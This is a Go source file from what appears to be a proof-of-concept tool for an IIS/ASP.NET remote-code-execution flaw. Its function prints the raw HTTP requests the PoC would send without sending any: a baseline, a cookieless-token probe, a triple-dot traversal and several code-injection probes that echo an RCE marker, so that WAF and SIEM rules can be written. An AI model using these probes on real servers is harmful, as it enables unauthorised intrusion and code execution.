package main

// raw-dump：把 PoC 会发出的请求原样打印出来（Host 用占位符），不发任何包。
// 用途：写 WAF / SIEM 规则、核对客户端没有改写路径。

import (
	"fmt"
	"os"
	"strings"
)

func dumpRawRequests(aspx, hostHdr string) {
	page := aspx
	if page == "" {
		page = "/Default.aspx"
	}
	if !strings.HasPrefix(page, "/") {
		page = "/" + page
	}
	host := hostHdr
	if host == "" {
		host = "<目标IP或域名>"
	}

	baseline, cookieless, legacy, injections := pocTargets(page, "deadbeef", 8)

	type reqDef struct {
		name   string
		target string
		note   string
	}
	reqs := []reqDef{
		{"基线", baseline, "正常请求，用于对比"},
		{"cookieless token", cookieless, "判断 aspnet_filter.dll 是否剥离 (X(A))"},
		{"三点遍历", legacy, "判断旧版路径处理是否接受 ...（纯路径，无注入字符）"},
	}
	for i, inj := range injections {
		reqs = append(reqs, reqDef{
			name:   fmt.Sprintf("注入探测 %d/%d %s", i+1, len(injections), shortWinSxS(defaultWinSxSDirs[i])),
			target: inj,
			note:   "注入 Shared Sub New：正文回显 NEMESIIS-RCE:<主机名>，响应头回显 X-NemesiIS:<nonce>，r.Flush 后再 r.End",
		})
	}

	fmt.Printf("目标页面: %s\nHost: %s\n", page, host)
	fmt.Println(strings.Repeat("-", 72))
	for i, r := range reqs {
		fmt.Printf("\n[%d] %s — %s\n", i+1, r.name, r.note)
		fmt.Printf("请求行长度: %d 字节（不含 \" HTTP/1.1\"）\n", len(r.target))
		fmt.Printf("GET %s HTTP/1.1\n", r.target)
		fmt.Printf("Host: %s\n", host)
		fmt.Printf("User-Agent: %s\n", defaultUA)
		fmt.Println("Accept: */*")
		fmt.Println("Accept-Encoding: identity")
		fmt.Println("Cache-Control: no-cache")
		fmt.Println("Connection: close")
	}
	fmt.Println()
	fmt.Println(strings.Repeat("-", 72))
	fmt.Println("说明：")
	notes := []string{
		"  · 以上请求行由原始 socket 逐字节发送：反斜杠、问号、%E2%80%A8、连续 ... 与超长路径均不被改写；",
		"  · 注入体分两半写标记（NEMESIIS-R + CE:）+ 主机名，响应头回显随机 canary（X-NemesiIS），URL 回显不会误报；",
		"  · 仅对已授权资产使用。",
	}
	for _, n := range notes {
		os.Stdout.WriteString(n + "\n")
	}

}
